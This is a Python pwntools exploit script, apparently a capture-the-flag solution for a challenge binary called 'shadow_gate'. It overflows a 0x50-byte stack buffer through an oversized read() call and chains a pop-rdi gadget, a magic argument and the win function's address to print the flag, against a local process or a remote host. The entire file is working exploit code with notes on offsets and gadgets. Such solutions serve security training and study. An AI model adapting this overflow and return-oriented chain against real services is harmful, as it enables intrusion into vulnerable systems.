#!/usr/bin/env python3
"""Shadow Gate ret2win exploit.

The read() call in the auth prompt reads 0x200 bytes into an 0x50-byte
stack buffer.  No canary.  No PIE.  Win function at 0x4012c9 prints
the flag from /flag.txt, but only if its first argument (RDI) equals
0xc0ffee42.  Use the pop rdi; ret gadget at 0x4013cc.
"""
import argparse
import re
from pwn import *

WIN = 0x4012C9
POP_RDI = 0x4013CC
RET = 0x4013CD  # single ret, keeps the stack 16-byte aligned for win()
MAGIC = 0xC0FFEE42
OFFSET = 0x58  # 0x50 buffer + 8 saved rbp


def build_payload():
    payload = b"A" * OFFSET
    payload += p64(POP_RDI)
    payload += p64(MAGIC)
    payload += p64(RET)
    payload += p64(WIN)
    return payload


def solve(remote_host=None, remote_port=9001):
    if remote_host:
        io = remote(remote_host, remote_port)
    else:
        io = process("./shadow_gate")

    io.recvuntil(b"Enter authorization code:")
    payload = build_payload()
    io.send(payload)
    # read() will block until EOF/newline? read() returns after any data;
    # we send a newline too so the terminal prompt is clean.
    io.send(b"\n")

    try:
        data = io.recvall(timeout=5)
    except EOFError:
        data = b""
    text = data.decode(errors="replace")
    print(text)
    m = re.search(r"FLAG:\s*(\S+)", text)
    if m:
        log.success("FLAG: " + m.group(1))
    return data


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--host")
    p.add_argument("--port", type=int, default=9001)
    args = p.parse_args()
    solve(args.host, args.port)
